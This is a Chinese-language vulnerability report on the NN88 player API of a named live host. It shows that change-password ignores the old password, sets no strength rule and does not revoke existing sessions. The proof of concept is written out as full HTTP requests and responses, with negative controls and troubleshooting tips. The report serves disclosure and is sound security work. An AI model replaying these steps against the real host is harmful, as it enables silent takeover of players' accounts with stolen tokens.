# NN88 玩家 API /auth/change-password 不校验旧口令（改密接管 + 会话不吊销）

## 0. 结论

`POST /auth/change-password` 的鉴权门槛只有「一枚有效 Bearer player JWT」：

* `oldPassword` 字段被完全忽略 —— 传错值、空串、甚至不传，都返回 `201` 且改密立即生效。
* 改密后**既有 JWT 不被吊销** —— 改密前签发的同一枚 token 继续能访问 `/player/profile`（200）。
* `newPassword` 无任何强度校验 —— `{"newPassword":"12345"}` → 201。
* 跨账号不可 —— body/query 里的 `userId` / `id` / `email` / `playerId` / `targetUserId` / `?id=<他人uuid>` 全部被忽略，始终只改调用者本人。

影响：任一泄露/被窃的玩家令牌（有效期 7 天）可静默轮换口令，永久接管并锁定真实玩家 —— 本人用旧口令登录 401，且无法通过「自己改密」自保（改密入口同样不验证旧口令，但攻击者也无需旧口令，谁持有令牌谁赢）。

## 1. 前置条件

* API 主机可达：`nn88-prod-api.<brand>.club`（实测 `nn88-prod-api.88niuniu.club` → `13.140.64.112:443`，按 Host 头路由；80/tcp 亦明文发布）。
* 一枚 `typ=player` 的 JWT，claims 形如：

```json
{"id":"<player uuid>","typ":"player","iat":1794452320,"exp":1795057120,"jti":"<uuid>"}
```

  `exp - iat = 604800`（7 天）。
* 自建号可自助取得（无需邮箱验证）：

```http
POST /auth/register HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Content-Type: application/json

{"email":"artex-<rand>@example.com","password":"<强口令>","phone":"+6012xxxxxxx"}
```
→ `HTTP 201`（body 为空）

```http
POST /auth/login HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Content-Type: application/json

{"email":"artex-<rand>@example.com","password":"<强口令>","device":{"key":"<43 字节 base64url>","platform":"web"}}
```
→ `HTTP 201 {"success":true,"data":{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6..."}}`

  `device.key` 是 43 字节 base64url（32 字节随机）；同一 key 复用可让多次登录共享同一设备记录。

## 2. 主判据：错误旧口令照样改密成功

```http
POST /auth/change-password HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Authorization: Bearer <player JWT>
Content-Type: application/json

{"oldPassword":"DefinitelyWrong!42","newPassword":"<新口令>"}
```
→ `HTTP 201`，`Content-Length: 0`

（对照：`oldPassword` 传空串 `<REDACTED>` 或不传该字段，同样 201。）

## 3. 会话未吊销：改密前的旧 token 继续有效

```http
GET /player/profile HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Authorization: Bearer <步骤2 改密前签发的同一 token>
```
→ `HTTP 200`，回显 `{"id":"<player uuid>","tenant_id":"...","email":"artex-<rand>@example.com","status":"ACTIVE","is_test":false,...}`

## 4. 改密真实落地（新口令可用 / 旧口令失效）

```http
POST /auth/login HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Content-Type: application/json

{"email":"artex-<rand>@example.com","password":"<新口令>","device":{"key":"<同一 device key>","platform":"web"}}
```
→ `HTTP 201`，下发新 token

```http
POST /auth/login HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Content-Type: application/json

{"email":"artex-<rand>@example.com","password":"<原口令>","device":{"key":"<同一 device key>","platform":"web"}}
```
→ `HTTP 401 {"message":"Unauthorized","statusCode":401}`

## 5. 阴性对照与边界

| 变体 | 请求 | 结果 |
|---|---|---|
| 无令牌 | `POST /auth/change-password {"newPassword":"x"}` | `401 {"statusCode":401,"message":"[2001] Missing bearer token","error":"INVALID_TOKEN","code":2001}` |
| 空 body | `POST /auth/change-password {}` | `400 {"message":["newPassword should not be empty","newPassword must be a string"],"statusCode":400}` |
| 弱口令 | `{"newPassword":"12345"}` | `201`（无强度策略） |
| 跨账号 | body 加 `userId`/`id`/`email`/`targetUserId`/`playerId`，或 `?id=<他人 uuid>` | 全部 `201`，但只改调用者本人；受害者账号口令不变 |

结论：门槛只有「一枚 player JWT」，没有旧口令证明、没有二次校验、没有会话吊销、没有口令强度。不能横向打他人账号 —— 必须先拿到目标本人的令牌。

## 6. 判据汇总（为什么判定成立）

1. 明确错误的 `oldPassword` → 201，证明该字段未被校验。
2. 新旧口令登录差分（201 / 401）证明改密真实写入数据库，不是空操作。
3. 旧 token 改密后仍 200，证明无会话吊销。
4. 无 token → 401，证明路径本身受保护，问题出在「保护只看令牌存不存在」而非未鉴权。

## 7. 失败时的常见原因

* 拿到的不是 `typ=player` 的令牌（比如超管控制台 token）→ 走别的授权域，接口可能 401/403。
* `device.key` 长度不是 43 字节 base64url → 登录返回 400。
* 请求打到 `superadmin` 侧路由或错 Host → 404/401 信封不同。
* 本机有系统代理时响应被代理页污染 → 一律 `curl --noproxy '*'`；证书链不全加 `-k`。
* 想通过 body 字段改他人账号 → 该实现忽略目标字段，属已证否路线。

## 8. 相关面（同目标，不同漏洞，勿混淆）

* 生产/开发 api 与 game-server 未鉴权 `/health` 泄露构建版本与 Docker 容器短 ID。
* 超管控制台 API `POST /auth/register` 未授权开放注册 + 邮箱存在性 oracle（自建号拿不到会话）。